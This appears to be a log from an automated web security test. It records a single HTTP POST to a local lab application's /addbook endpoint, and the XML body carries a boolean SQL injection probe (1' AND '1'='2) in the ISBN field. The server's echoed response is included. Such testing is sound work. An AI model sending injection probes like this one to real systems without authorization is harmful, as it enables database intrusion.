# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-1
- **Identifier**: sqli_boolean_false_probe
- **Call ID**: 3Kv3m5pybzC5AcUfge9loz1JzY8

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: xml=%3C%3Fxml%20version%3D%221.0%22%3F%3E%0A%3CBook%3E%0A%20%20%3CTitle%3ESQLiBoolFalse%3C%2FTitle%3E%0A%20%20%3CISBN%3E1%27%20AND%20%271%27%3D%272%3C%2FISBN%3E%0A%20%20%3CEditor%3EJohn%20Doe%3C%2FEditor%3E%0A%20%20%3CPublisher%3ENY%20Publishing%20House%3C%2FPublisher%3E%0A%20%20%3CChapters%3E%0A%20%20%20%20%3CChapter%20id%3D%221%22%3E%0A%20%20%20%20%20%20%3CTitle%3EIntroduction%3C%2FTitle%3E%0A%20%20%20%20%20%20%3CAuthor%3EHans%20Solo%3C%2FAuthor%3E%0A%20%20%20%20%20%20%3CPages%3E1-42%3C%2FPages%3E%0A%20%20%20%20%20%20%3CContact%3Ehans%40nyph.com%3C%2FContact%3E%0A%20%20%20%20%3C%2FChapter%3E%0A%20%20%3C%2FChapters%3E%0A%3C%2FBook%3E
content-type: application/x-www-form-urlencoded
https: auto
method: POST
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:5000/addbook
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:5000/addbook)
[info] request packet (889 bytes):
POST /addbook HTTP/1.1
Host: 127.0.0.1:5000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 642

xml=%3C%3Fxml%20version%3D%221.0%22%3F%3E%0A%3CBook%3E%0A%20%20%3CTitle%3ESQLiBoolFalse%3C%2FTitle%3E%0A%20%20%3CISBN%3E1%27%20AND%20%271%27%3D%272%3C%2FISBN%3E%0A%20%20%3CEditor%3EJohn%20Doe%3C%2FEditor%3E%0A%20%20%3CPublisher%3ENY%20Publishing%20House%3C%2FPublisher%3E%0A%20%20%3CChapters%3E%0A%20%20%20%20%3CChapter%20id%3D%221%22%3E%0A%20%20%20%20%20%20%3CTitle%3EIntroduction%3C%2FTitle%3E%0A%20%20%20%20%20%20%3CAuthor%3EHans%20Solo%3C%2FAuthor%3E%0A%20%20%20%20%20%20%3CPages%3E1-42%3C%2FPages%3E%0A%20%20%20%20%20%20%3CContact%3Ehans%40nyph.com%3C%2FContact%3E%0A%20%20%20%20%3C%2FChapter%3E%0A%20%20%3C%2FChapters%3E%0A%3C%2FBook%3E
[info] remote 127.0.0.1:5000 is open
[info] dns: 188ns, connect: 710.493µs, server: 1.864265ms, total: 13.61231ms
[info] response: HTTP/1.1 200 OK (body size: 658)
[info] request packet [size:889] saved to /home/djx/yakit-projects/temp/http-request-1757271275.txt
[info] response packet [size:832] saved to /home/djx/yakit-projects/temp/http-response-152761317.txt
[info] response packet (832 bytes):
HTTP/1.1 200 OK
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Tue, 15 Dec 2026 15:39:30 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 658

    <html>
      <body>
        <!-- templates/result.html -->
<!-- templates/base.html -->
<!doctype html>
<html lang="en">
<head>
    <meta charset="utf-8">
    <title>XML Result</title>
</head>
<body>
    
    <pre>You have append this book successfully !</pre>
    <p>Result:</p>
    <pre><Book>
  <Title>SQLiBoolFalse</Title>
  <ISBN>1' AND '1'='2</ISBN>
  <Editor>John Doe</Editor>
  <Publisher>NY Publishing House</Publisher>
  <Chapters>
    <Chapter id="1">
      <Title>Introduction</Title>
      <Author>Hans Solo</Author>
      <Pages>1-42</Pages>
      <Contact>hans@nyph.com</Contact>
    </Chapter>
  </Chapters>
</Book></pre>

</body>
</html>
``````````

## STDERR

(empty)
